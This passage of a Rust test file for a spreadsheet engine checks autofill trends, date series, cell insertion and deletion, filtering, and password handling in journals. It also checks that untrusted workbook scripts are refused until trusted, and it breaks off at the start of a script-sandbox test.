    assert_eq!(v(&s, "H2"), Value::Number(46055.5));
    s.execute("cell.set", json!({"cell": "I1", "input": "1/15/2026 6:00"})).unwrap();
    s.execute("cell.set", json!({"cell": "I2", "input": "2/15/2026 6:00"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "I1:I2", "target": "I1:I3"})).unwrap();
    assert_eq!(v(&s, "I3"), Value::Number(46096.25));
    s.execute("cell.set", json!({"cell": "J1", "input": "1/31/2026 12:00"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "J1:J2", "type": "date", "dateUnit": "month"})).unwrap();
    assert_eq!(v(&s, "J2"), Value::Number(46081.5));
}

#[test]
fn linear_and_growth_trend_continue_the_fitted_line_or_curve() {
    let mut s = s();
    let nums = |s: &Session, cells: &[&str]| cells.iter().map(|c| v(s, c)).collect::<Vec<_>>();
    let n = |xs: &[f64]| xs.iter().map(|x| Value::Number(*x)).collect::<Vec<_>>();
    let fill =
        |s: &mut Session, src: &str, target: &str, mode: &str| s.execute("edit.autoFill", json!({"source": src, "target": target, "mode": mode}));
    // The examples on Excel's "Project values in a series" page: 1, 2 and 1, 3 for both trends, 2, 3
    // for Growth Trend and 100, 95 for Linear Trend. 2, 3 gives 4, 5, 6 by Linear Trend.
    for (col, start, linear, growth) in [
        ("A", [1.0, 2.0], [3.0, 4.0, 5.0], [4.0, 8.0, 16.0]),
        ("B", [1.0, 3.0], [5.0, 7.0, 9.0], [9.0, 27.0, 81.0]),
        ("C", [2.0, 3.0], [4.0, 5.0, 6.0], [4.5, 6.75, 10.125]),
    ] {
        s.execute("range.setValues", json!({"range": format!("{col}1"), "values": [[start[0]], [start[1]]]})).unwrap();
        let (src, target) = (format!("{col}1:{col}2"), format!("{col}1:{col}5"));
        let cells: Vec<String> = (3..=5).map(|r| format!("{col}{r}")).collect();
        let cells: Vec<&str> = cells.iter().map(String::as_str).collect();
        fill(&mut s, &src, &target, "linearTrend").unwrap();
        assert_eq!(nums(&s, &cells), n(&linear), "Linear Trend from {start:?}");
        fill(&mut s, &src, &target, "growthTrend").unwrap();
        assert_eq!(nums(&s, &cells), n(&growth), "Growth Trend from {start:?}");
    }
    s.execute("range.setValues", json!({"range": "F1", "values": [[100], [95]]})).unwrap();
    fill(&mut s, "F1:F2", "F1:F4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["F3", "F4"]), n(&[90.0, 85.0]));
    // Three numbers: the targets follow the best fit and the source keeps its values. 1, 3, 4 fit
    // y = 1.5x + 7/6; 1, 2, 8 fit y = 0.8909·2.8284^x.
    s.execute("range.setValues", json!({"range": "D1", "values": [[1, 1], [3, 2], [4, 8]]})).unwrap();
    fill(&mut s, "D1:D3", "D1:D5", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["D1", "D2", "D3", "D4", "D5"]), n(&[1.0, 3.0, 4.0, 5.66666666666667, 7.16666666666667]));
    fill(&mut s, "E1:E3", "E1:E4", "growthTrend").unwrap();
    assert_eq!(nums(&s, &["E1", "E2", "E3", "E4"]), n(&[1.0, 2.0, 8.0, 20.158736798318]));
    // Upward and leftward the trend continues backward: 1, 2 gives 0 and -1, or 0.5 and 0.25.
    s.execute("range.setValues", json!({"range": "G3", "values": [[1], [2]]})).unwrap();
    fill(&mut s, "G3:G4", "G1:G4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["G2", "G1"]), n(&[0.0, -1.0]));
    s.execute("range.setValues", json!({"range": "J1", "values": [[1, 2]]})).unwrap();
    fill(&mut s, "J1:K1", "H1:K1", "growthTrend").unwrap();
    assert_eq!(nums(&s, &["I1", "H1"]), n(&[0.5, 0.25]));
    // Negative numbers grow away from zero: -2, -4 gives -8.
    s.execute("range.setValues", json!({"range": "L1", "values": [[-2], [-4]]})).unwrap();
    fill(&mut s, "L1:L2", "L1:L3", "growthTrend").unwrap();
    assert_eq!(v(&s, "L3"), Value::Number(-8.0));
    // A tiny start with a huge factor still reaches 1e300 without overflowing on the way.
    s.execute("range.setValues", json!({"range": "S1", "values": [[1e-200], [1e-100]]})).unwrap();
    fill(&mut s, "S1:S2", "S1:S6", "growthTrend").unwrap();
    let Value::Number(s6) = v(&s, "S6") else { panic!("S6 is {:?}", v(&s, "S6")) };
    assert!((s6 / 1e300 - 1.0).abs() < 1e-9, "S6 = {s6}");
    // Numbers near the largest double continue their line without a sum overflowing: two equal
    // numbers repeat, and 1e308 four times then 0 fit a step of -2e307 and continue at 2e307.
    s.execute("range.setValues", json!({"range": "T1", "values": [[1e308, 1e308], [1e308, 1e308], [0, 1e308], [0, 1e308], [0, 0]]})).unwrap();
    fill(&mut s, "T1:T2", "T1:T3", "linearTrend").unwrap();
    fill(&mut s, "U1:U5", "U1:U6", "linearTrend").unwrap();
    for (cell, want) in [("T3", 1e308), ("U6", 2e307)] {
        let Value::Number(got) = v(&s, cell) else { panic!("{cell} is {:?}", v(&s, cell)) };
        assert!((got / want - 1.0).abs() < 1e-9, "{cell} = {got}");
    }
    // A lone number repeats, and dates a month apart step by their days, not by months.
    s.execute("cell.set", json!({"cell": "M1", "input": "7"})).unwrap();
    fill(&mut s, "M1", "M1:M2", "linearTrend").unwrap();
    assert_eq!(v(&s, "M2"), Value::Number(7.0));
    // It repeats unchanged, with every digit and at any size, by either trend.
    s.execute("range.setValues", json!({"range": "V1", "values": [[1e308, 0.12345678901234567]]})).unwrap();
    fill(&mut s, "V1", "V1:V3", "growthTrend").unwrap();
    fill(&mut s, "W1", "W1:W3", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["V2", "V3", "W2", "W3"]), n(&[1e308, 1e308, 0.12345678901234567, 0.12345678901234567]));
    // The smallest double three times repeats rather than averaging to zero.
    let tiny = f64::from_bits(1);
    s.execute("range.setValues", json!({"range": "X1", "values": [[tiny], [tiny], [tiny]]})).unwrap();
    fill(&mut s, "X1:X3", "X1:X4", "linearTrend").unwrap();
    assert_eq!(v(&s, "X4"), Value::Number(tiny));
    // The two smallest doubles continue their step: 1 and 2 times the smallest give 3 and 4 times it.
    s.execute("range.setValues", json!({"range": "AD1", "values": [[tiny], [f64::from_bits(2)]]})).unwrap();
    fill(&mut s, "AD1:AD2", "AD1:AD4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["AD3", "AD4"]), n(&[f64::from_bits(3), f64::from_bits(4)]));
    // Huge numbers three times repeat exactly: the largest double, and one with 14 digits.
    let (big, big14) = (f64::MAX, 1.7976931348623e308);
    s.execute("range.setValues", json!({"range": "Y1", "values": [[big, big14], [big, big14], [big, big14]]})).unwrap();
    fill(&mut s, "Y1:Z3", "Y1:Z4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["Y4", "Z4"]), n(&[big, big14]));
    // Growth Trend repeats the same number exactly too, huge, tiny or below zero.
    s.execute("range.setValues", json!({"range": "AA1", "values": [[1e300, 1e-300, -0.3], [1e300, 1e-300, -0.3]]})).unwrap();
    fill(&mut s, "AA1:AC2", "AA1:AC4", "growthTrend").unwrap();
    assert_eq!(nums(&s, &["AA4", "AB4", "AC4"]), n(&[1e300, 1e-300, -0.3]));
    s.execute("cell.set", json!({"cell": "N1", "input": "1/15/2026"})).unwrap();
    s.execute("cell.set", json!({"cell": "N2", "input": "2/15/2026"})).unwrap();
    fill(&mut s, "N1:N2", "N1:N3", "linearTrend").unwrap();
    assert_eq!(v(&s, "N3"), Value::Number(46099.0), "2/15/2026 plus 31 days");
    // Text or an empty cell in the source, and zero or mixed signs for Growth Trend, are refused
    // and fill nothing.
    s.execute("range.setValues", json!({"range": "O1", "values": [[1, 1, 0], ["x", -2, 2]]})).unwrap();
    assert!(fill(&mut s, "O1:O2", "O1:O3", "linearTrend").is_err());
    assert!(fill(&mut s, "P1:P2", "P1:P3", "growthTrend").is_err());
    assert!(fill(&mut s, "Q1:Q2", "Q1:Q3", "growthTrend").is_err());
    assert!(fill(&mut s, "R1:R2", "R1:R3", "linearTrend").is_err());
    assert_eq!(nums(&s, &["O3", "P3", "Q3", "R3"]), [Value::Empty, Value::Empty, Value::Empty, Value::Empty]);
    fill(&mut s, "P1:P2", "P1:P3", "linearTrend").unwrap();
    assert_eq!(v(&s, "P3"), Value::Number(-5.0));
}

#[test]
fn trend_fills_are_offered_for_numbers_only() {
    let mut s = s();
    let offered = |s: &Session, src: &str, target: &str, growth: bool| {
        let r = |a: &str| gridcraft_core::RangeRef::parse(a).unwrap();
        crate::fill::trend_applies(&s.doc().unwrap().wb, 0, r(src), r(target), growth)
    };
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, -1, 1], [2, -3, "x"]]})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "=A1"})).unwrap();
    s.execute("cell.set", json!({"cell": "D2", "input": "5"})).unwrap();
    assert!(offered(&s, "A1:A2", "A1:A5", false) && offered(&s, "A1:A2", "A1:A5", true));
    // Down A1:B2, each column keeps one sign; across it, row 1 holds 1 and -1.
    assert!(offered(&s, "A1:B2", "A1:B5", true));
    assert!(offered(&s, "A1:B2", "A1:E2", false) && !offered(&s, "A1:B2", "A1:E2", true));
    let r = |a: &str| gridcraft_core::RangeRef::parse(a).unwrap();
    assert_eq!(crate::fill::trends_that_apply(&s.doc().unwrap().wb, 0, r("A1:B2"), r("A1:E2")), (true, false));
    assert_eq!(crate::fill::trends_that_apply(&s.doc().unwrap().wb, 0, r("A1:B2"), r("A1:B5")), (true, true));
    assert!(!offered(&s, "C1:C2", "C1:C4", false), "text");
    assert!(!offered(&s, "D1:D2", "D1:D4", false), "a formula");
    assert!(!offered(&s, "E1:E2", "E1:E4", false), "empty cells");
    // A fill `edit.autoFill` refuses is not offered: five columns down to the last row is more than
    // MAX_FILL_CELLS cells, and a target that doesn't hold the source in a corner.
    s.execute("range.setValues", json!({"range": "F1", "values": [[1, 2, 3, 4, 5], [2, 4, 6, 8, 10]]})).unwrap();
    assert!(offered(&s, "F1:J2", "F1:J1000", false) && offered(&s, "F1:J2", "F1:J1000", true));
    assert!(!offered(&s, "F1:J2", "F1:J1048576", false) && !offered(&s, "F1:J2", "F1:J1048576", true), "too large");
    assert!(!offered(&s, "F1:J2", "F2:J5", false), "source outside the target");
}

#[test]
fn trend_fills_fit_each_lane_of_a_two_dimensional_source() {
    let mut s = s();
    let nums = |s: &Session, cells: &[&str]| cells.iter().map(|c| v(s, c)).collect::<Vec<_>>();
    let n = |xs: &[f64]| xs.iter().map(|x| Value::Number(*x)).collect::<Vec<_>>();
    let fill =
        |s: &mut Session, src: &str, target: &str, mode: &str| s.execute("edit.autoFill", json!({"source": src, "target": target, "mode": mode}));
    // Down: column A holds 1, 2 and column B 10, 20, and one command fits each column on its own.
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 10], [2, 20]]})).unwrap();
    let down = ["A3", "A4", "A5", "B3", "B4", "B5"];
    fill(&mut s, "A1:B2", "A1:B5", "linearTrend").unwrap();
    assert_eq!(nums(&s, &down), n(&[3.0, 4.0, 5.0, 30.0, 40.0, 50.0]));
    fill(&mut s, "A1:B2", "A1:B5", "growthTrend").unwrap();
    assert_eq!(nums(&s, &down), n(&[4.0, 8.0, 16.0, 40.0, 80.0, 160.0]));
    // Across: row 1 holds 1, 10 and row 2 holds 2, 20, and each row is fitted on its own.
    s.execute("range.setValues", json!({"range": "H1", "values": [[1, 10], [2, 20]]})).unwrap();
    let across = ["J1", "K1", "L1", "J2", "K2", "L2"];
    fill(&mut s, "H1:I2", "H1:L2", "linearTrend").unwrap();
    assert_eq!(nums(&s, &across), n(&[19.0, 28.0, 37.0, 38.0, 56.0, 74.0]));
    fill(&mut s, "H1:I2", "H1:L2", "growthTrend").unwrap();
    assert_eq!(nums(&s, &across), n(&[100.0, 1000.0, 10000.0, 200.0, 2000.0, 20000.0]));
    // The sources keep their values.
    assert_eq!(nums(&s, &["A1", "A2", "B1", "B2", "H1", "I1", "H2", "I2"]), n(&[1.0, 2.0, 10.0, 20.0, 1.0, 10.0, 2.0, 20.0]));
}

#[test]
fn a_trend_fill_undoes_as_one_step() {
    let mut s = s();
    let nums = |s: &Session, cells: &[&str]| cells.iter().map(|c| v(s, c)).collect::<Vec<_>>();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 10], [2, 20]]})).unwrap();
    s.execute("cell.set", json!({"cell": "A4", "input": "99"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1:B2", "target": "A1:B5", "mode": "linearTrend"})).unwrap();
    assert_eq!(v(&s, "A4"), Value::Number(4.0));
    s.execute("edit.undo", json!({})).unwrap();
    // The targets are back as they were (empty, and 99 in A4), and the source is unchanged.
    assert_eq!(
        nums(&s, &["A3", "A4", "A5", "B3", "B4", "B5"]),
        [Value::Empty, Value::Number(99.0), Value::Empty, Value::Empty, Value::Empty, Value::Empty]
    );
    assert_eq!(nums(&s, &["A1", "A2", "B1", "B2"]), [Value::Number(1.0), Value::Number(2.0), Value::Number(10.0), Value::Number(20.0)]);
}

#[test]
fn only_a_number_in_a_date_format_offers_the_date_fills() {
    let mut s = s();
    let dates = |s: &Session, a: &str| crate::fill::starts_with_date(&s.doc().unwrap().wb, 0, gridcraft_core::RangeRef::parse(a).unwrap());
    s.execute("cell.set", json!({"cell": "A1", "input": "1/31/2026"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "7"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A2", "code": "0 \"days\""})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "46053"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A3", "code": "YYYY-MM-DD"})).unwrap();
    s.execute("cell.set", json!({"cell": "A4", "input": "=A1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A5", "input": "13:30"})).unwrap();
    assert!(dates(&s, "A1") && dates(&s, "A3"), "m/d/yyyy and YYYY-MM-DD are dates");
    assert!(!dates(&s, "A2"), "quoted text in a number format is not a date field");
    assert!(!dates(&s, "A4"), "a formula is not offered");
    assert!(!dates(&s, "A5"), "a time is not a date");
    assert!(!dates(&s, "A6"), "an empty cell is not a date");
}

#[test]
fn insert_delete_cells_adjust() {
    let formula = |s: &mut Session, a: &str| s.execute("cell.get", json!({"cell": a})).unwrap()["formula"].clone();
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3], [4], [5]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=SUM(A1:A5)"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=A4*10"})).unwrap();
    s.execute("cell.set", json!({"cell": "C3", "input": "=SUM(A1:B5)"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Fourth", "refersTo": "=Sheet1!$A$4"})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A4:A5", "rule": {"type": "cellIs", "operator": "greater", "value": "3", "preset": "redText"}}),
    )
    .unwrap();
    s.execute("data.validation", json!({"range": "A5", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:A5", "type": "line"})).unwrap();
    // Insert A3 shifting down: ranges across the insertion grow, references below move.
    s.execute("home.insertCells", json!({"range": "A3", "shift": "down"})).unwrap();
    assert_eq!(formula(&mut s, "C1"), "=SUM(A1:A6)");
    assert_eq!(formula(&mut s, "C2"), "=A5*10");
    assert_eq!(formula(&mut s, "C3"), "=SUM(A1:B5)");
    assert_eq!(v(&s, "C2"), Value::Number(40.0));
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert_eq!(s.doc().unwrap().wb.names[0].formula, "Sheet1!$A$5");
    assert_eq!(sh.cond_formats[0].ranges[0].a1(), "A5:A6");
    assert_eq!(sh.validations[0].ranges[0].a1(), "A6");
    assert_eq!(sh.charts[0].series[0].values, "Sheet1!$A$1:$A$6");
    // Delete A5 (the 4) shifting up: references to it become #REF!, those below move up.
    s.execute("home.deleteCells", json!({"range": "A5", "shift": "up"})).unwrap();
    assert_eq!(formula(&mut s, "C1"), "=SUM(A1:A5)");
    assert_eq!(formula(&mut s, "C2"), "=#REF!*10");
    assert_eq!(s.doc().unwrap().wb.names[0].formula, "#REF!");
    assert_eq!(v(&s, "C1"), Value::Number(11.0));
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert_eq!(sh.cond_formats[0].ranges[0].a1(), "A5");
    assert_eq!(sh.validations[0].ranges[0].a1(), "A5");
    assert_eq!(sh.charts[0].series[0].values, "Sheet1!$A$1:$A$5");
    // Shifting right and left.
    s.execute("range.setValues", json!({"range": "E1", "values": [[1, 2, 3]]})).unwrap();
    s.execute("cell.set", json!({"cell": "E3", "input": "=G1+SUM(E1:G1)"})).unwrap();
    s.execute("home.insertCells", json!({"range": "F1", "shift": "right"})).unwrap();
    assert_eq!(formula(&mut s, "E3"), "=H1+SUM(E1:H1)");
    s.execute("home.deleteCells", json!({"range": "E1:F1", "shift": "left"})).unwrap();
    assert_eq!(formula(&mut s, "E3"), "=F1+SUM(E1:F1)");
    assert_eq!(v(&s, "E3"), Value::Number(8.0));
}

#[test]
fn sort_and_filter() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Score"], ["b", 2], ["c", 3], ["a", 1]]})).unwrap();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    s.execute("data.sortDescending", json!({})).unwrap();
    assert_eq!(v(&s, "A2"), Value::from("c"));
    assert_eq!(v(&s, "A1"), Value::from("Name"));
    s.execute("data.filter", json!({})).unwrap();
    let r = s.execute("data.filterBy", json!({"column": "B", "custom": {"op": ">", "value": "1"}})).unwrap();
    assert_eq!(r["hiddenRows"], 1);
}

/// Delete and the Clear commands on a filtered selection clear only the rows showing, as in
/// Excel (#1419); rows hidden by hand are cleared with the rest.
#[test]
fn clearing_a_filtered_selection_leaves_the_rows_the_filter_hides() {
    let mut s = s();
    let rows = [["Name", "Status"], ["John", "Active"], ["Mary", "Inactive"], ["David", "Active"], ["Sarah", "Inactive"], ["Michael", "Active"]];
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("home.bold", json!({"range": "A2:A6", "on": true})).unwrap();
    s.execute("review.newNote", json!({"cell": "A3", "text": "note", "author": "Example"})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["Active"]})).unwrap();
    let bold = |s: &Session, a: &str| {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(a).unwrap())).font.bold
    };

    s.execute("edit.clearContents", json!({"range": "A2:A6"})).unwrap();
    for a in ["A2", "A4", "A6"] {
        assert_eq!(v(&s, a), Value::Empty, "{a} shows and is cleared");
    }
    assert_eq!(v(&s, "A3"), Value::from("Mary"));
    assert_eq!(v(&s, "A5"), Value::from("Sarah"));

    s.execute("edit.clearFormats", json!({"range": "A2:A6"})).unwrap();
    assert!(!bold(&s, "A2"));
    assert!(bold(&s, "A3"), "a filtered-out row keeps its format");

    s.execute("edit.clearAll", json!({"range": "A2:B6"})).unwrap();
    assert_eq!(v(&s, "B2"), Value::Empty);
    assert_eq!(v(&s, "B3"), Value::from("Inactive"));
    assert_eq!(v(&s, "A5"), Value::from("Sarah"));
    assert!(s.doc().unwrap().wb.active().unwrap().comments.contains_key(&CellRef::parse("A3").unwrap()));

    // Without the filter, a row hidden by hand is cleared like the rows around it.
    s.execute("data.clearFilter", json!({})).unwrap();
    s.execute("home.hideRows", json!({"rows": "5:5"})).unwrap();
    s.execute("edit.clearContents", json!({"range": "A3:A5"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::Empty);
    assert_eq!(v(&s, "A5"), Value::Empty);
}

/// Top 10 keeps the top or bottom N items or percent, ties at the threshold included.
#[test]
fn filter_top10_items_and_percent() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Score"], [5], [1], [9], [3], [9], [7], ["x"]]})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    // Top 2 items: 9, 9 (the "x" text row is hidden too).
    let r = s.execute("data.filterBy", json!({"column": "A", "top": {"count": 2}})).unwrap();
    assert_eq!(r["hiddenRows"], 5);
    // Bottom 2 items: 1, 3.
    let r = s.execute("data.filterBy", json!({"column": "A", "top": {"count": 2, "bottom": true}})).unwrap();
    assert_eq!(r["hiddenRows"], 5);
    // Top 50 percent of 6 numbers = 3 items; the threshold 7 keeps 9, 9, 7.
    let r = s.execute("data.filterBy", json!({"column": "A", "top": {"count": 50, "percent": true}})).unwrap();
    assert_eq!(r["hiddenRows"], 4);
}

/// Two Top 10 criteria on one column (possible in a native JSON file) each keep their own
/// cutoff: Top 3 and Bottom 4 of 1..5 keep 3 and 4.
#[test]
fn filter_top10_two_criteria_on_one_column() {
    use gridcraft_model::FilterCriterion;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["N"], [1], [2], [3], [4], [5]]})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    if let Some(af) = sh.autofilter.as_mut() {
        af.criteria = vec![
            (0, FilterCriterion::Top10 { bottom: false, percent: false, count: 3 }),
            (0, FilterCriterion::Top10 { bottom: true, percent: false, count: 4 }),
        ];
    }
    s.execute("data.reapply", json!({})).unwrap();
    let hidden: Vec<u32> = s.active().unwrap().wb.sheet(0).unwrap().rows.iter().filter(|(_, r)| r.hidden).map(|(k, _)| *k).collect();
    // Rows are 0-based: values 1, 2 and 5 sit on rows 1, 2 and 5.
    assert_eq!(hidden, vec![1, 2, 5]);
}

/// Turning the filter on with only the header row selected filters the data below it (#201).
#[test]
fn filter_on_a_selected_header_row_covers_the_data_below() {
    let mut s = s();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["Name", "City"], ["Ana", "SP"], ["Bia", "RJ"], ["Caio", "SP"], ["Duda", "BH"], ["Eva", "RJ"]]}),
    )
    .unwrap();
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    let r = s.execute("data.filter", json!({})).unwrap();
    assert_eq!(r["range"], "A1:B6");
    let r = s.execute("data.filterBy", json!({"column": "B", "values": ["SP"]})).unwrap();
    assert_eq!(r["hiddenRows"], 3);
    // An explicit range is taken as given.
    s.execute("data.filter", json!({})).unwrap();
    let r = s.execute("data.filter", json!({"range": "A1:B1"})).unwrap();
    assert_eq!(r["range"], "A1:B1");
}

#[test]
fn protection_passwords_stay_out_of_the_journal_and_recorded_scripts() {
    const PW: &str = "synthetic-pw-7319";
    let mut s = s();
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute("review.protectSheet", json!({"password": PW, "formatCells": true})).unwrap();
    // The password still protects the sheet; the refused attempt isn't journaled.
    assert!(s.execute("review.unprotectSheet", json!({})).is_err());
    s.execute("review.unprotectSheet", json!({"password": PW})).unwrap();
    s.execute("automate.recordActions", json!({"stop": true, "name": "Lock"})).unwrap();

    let journal = serde_json::to_string(&s.journal).unwrap();
    assert!(!journal.contains(PW), "{journal}");
    let params = |s: &Session, id: &str| s.journal.iter().find(|(c, _)| c == id).map(|(_, p)| p.clone());
    assert_eq!(params(&s, "review.protectSheet"), Some(json!({"formatCells": true})));
    assert_eq!(params(&s, "review.unprotectSheet"), Some(json!({})));

    // The recorded script is stored in the workbook, so it is saved with the file.
    let bytes = crate::io::save_bytes(&s.doc().unwrap().wb, "book.xlsx").unwrap();
    let (reopened, _) = crate::io::open_bytes("book.xlsx", &bytes).unwrap();
    let script = reopened.names.iter().find(|n| n.name == "_sc_scripts").map(|n| n.formula.clone()).unwrap();
    assert!(script.contains("review.protectSheet"), "{script}");
    assert!(!script.contains(PW), "{script}");

    // The journal still replays: protection without a password, then unprotection.
    let mut r = self::s();
    for (id, p) in s.journal.iter().filter(|(id, _)| !id.starts_with("automate.")) {
        r.execute(id, p.clone()).unwrap_or_else(|e| panic!("{id}: {e}"));
        let prot = r.doc().unwrap().wb.active().unwrap().protection.clone();
        if id == "review.protectSheet" {
            assert!(prot.as_ref().is_some_and(|p| p.format_cells && p.password.is_none()), "{prot:?}");
        }
    }
    assert!(r.doc().unwrap().wb.active().unwrap().protection.is_none());
    s.execute("automate.runScript", json!({"name": "Lock"})).unwrap();
}

/// A session holding a workbook opened from file bytes whose `Fill` script sets B1 (#2178).
fn opened_with_script() -> Session {
    let mut author = s();
    author
        .execute("automate.newScript", json!({"name": "Fill", "commands": [{"command": "cell.set", "params": {"cell": "B1", "input": "ran"}}]}))
        .unwrap();
    let bytes = crate::io::save_bytes(&author.doc().unwrap().wb, "book.xlsx").unwrap();
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "downloaded.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    s
}

#[test]
fn scripts_written_in_this_session_run_without_a_trust_step() {
    let mut s = s();
    assert!(s.doc().unwrap().scripts_trusted);
    s.execute("automate.newScript", json!({"name": "Fill", "commands": [{"command": "cell.set", "params": {"cell": "B1", "input": "ran"}}]}))
        .unwrap();
    assert_eq!(s.execute("automate.runScript", json!({"name": "Fill"})).unwrap()["ran"], 1);
    assert_eq!(v(&s, "B1"), Value::Text("ran".into()));
}

#[test]
fn untrusted_workbook_scripts_are_refused_until_trusted() {
    let mut s = opened_with_script();
    s.ui_requests.clear();
    assert!(!s.doc().unwrap().scripts_trusted, "a workbook opened with scripts starts untrusted");
    let listed = s.execute("automate.allScripts", json!({})).unwrap();
    assert_eq!(listed[0]["trusted"], false, "{listed}");
    let err = s.execute("automate.runScript", json!({"name": "Fill"})).unwrap_err().to_string();
    assert!(err.contains("trust"), "{err}");
    assert_eq!(v(&s, "B1"), Value::Empty, "no step of an untrusted script runs");
    // Trust can't be smuggled in as a string, and nothing opens a dialog.
    assert!(s.execute("automate.runScript", json!({"name": "Fill", "trusted": "yes"})).is_err());
    assert!(s.ui_requests.is_empty(), "{:?}", s.ui_requests);

    // An explicit `trusted: true` runs it this once without trusting the workbook.
    s.execute("automate.runScript", json!({"name": "Fill", "trusted": true})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Text("ran".into()));
    assert!(!s.doc().unwrap().scripts_trusted);
    s.execute("cell.set", json!({"cell": "B1", "input": ""})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "Fill"})).is_err());

    // Trusting the workbook (the UI's Trust Scripts action) lets its scripts run this session.
    assert_eq!(s.execute("automate.trustScripts", json!({})).unwrap()["trusted"], true);
    s.execute("automate.runScript", json!({"name": "Fill"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Text("ran".into()));
    // A second window on the same workbook keeps the decision; withdrawing it disables them again.
    s.execute("view.newWindow", json!({})).unwrap();
    assert!(s.doc().unwrap().scripts_trusted);
    s.execute("automate.trustScripts", json!({"trusted": false})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "Fill"})).is_err());
}

#[test]
fn trust_scripts_only_defaults_to_trusted_when_the_flag_is_missing() {
    let mut s = opened_with_script();
    // A `trusted` that isn't a boolean is an error and leaves the workbook untrusted.
    for wrong in [json!("false"), json!("true"), json!(0), json!(1), json!(null), json!([true])] {
        let err = s.execute("automate.trustScripts", json!({"trusted": wrong})).unwrap_err().to_string();
        assert!(err.contains("trusted"), "{wrong}: {err}");
        assert!(!s.doc().unwrap().scripts_trusted, "{wrong} must not trust the workbook");
        assert!(s.execute("automate.runScript", json!({"name": "Fill"})).is_err());
    }
    // The refusal names where the Trust Scripts button actually is.
    let err = s.execute("automate.runScript", json!({"name": "Fill"})).unwrap_err().to_string();
    assert!(err.contains("View › Macros") && err.contains("automate.trustScripts"), "{err}");
    assert_eq!(s.execute("automate.trustScripts", json!({"trusted": false})).unwrap()["trusted"], false);
    assert!(!s.doc().unwrap().scripts_trusted);
    assert_eq!(s.execute("automate.trustScripts", json!({})).unwrap()["trusted"], true);
    assert!(s.doc().unwrap().scripts_trusted);
}

#[test]
fn scripts_leave_file_access_working_after_they_run() {
    // The sandbox a script runs in is lifted afterwards, also when a step fails.
    let dir = std::env::temp_dir().join(format!("gridcraft-script-sandbox-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let csv = dir.join("in.csv");
    std::fs::write(&csv, b"a,b\n1,2\n").unwrap();
    let csv = csv.to_string_lossy().to_string();
    let mut s = s();
    let bad_step = json!({"command": "cell.set", "params": {"cell": "not a cell", "input": "x"}});
    s.execute("automate.newScript", json!({"name": "Bad", "commands": [bad_step]})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "Bad"})).is_err());
    s.execute("automate.newScript", json!({"name": "Ok", "commands": [{"command": "cell.set", "params": {"cell": "A1", "input": "1"}}]})).unwrap();
    s.execute("automate.runScript", json!({"name": "Ok"})).unwrap();
    s.execute("data.fromTextCsv", json!({"path": csv})).unwrap();
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn get_data_refuses_json_with_too_many_fields_or_rows_before_building_rows() {
    let mut s = s();
    let wide = format!("[{}]", (0..=gridcraft_core::MAX_COLS).map(|i| format!("{{\"k{i}\":1}}")).collect::<Vec<_>>().join(","));
    let err = s.execute("data.fromTextCsv", json!({"text": wide})).unwrap_err().to_string();
    assert!(err.contains("more fields"), "{err}");
    // MAX_ROWS objects plus the header row are one too many.
    let tall = format!("[{}]", vec!["{}"; gridcraft_core::MAX_ROWS as usize].join(","));
    let err = s.execute("data.fromTextCsv", json!({"text": tall})).unwrap_err().to_string();
    assert!(err.contains("more rows"), "{err}");
}

#[test]
fn scripts_cannot_reach_outside_the_workbook_even_when_trusted() {
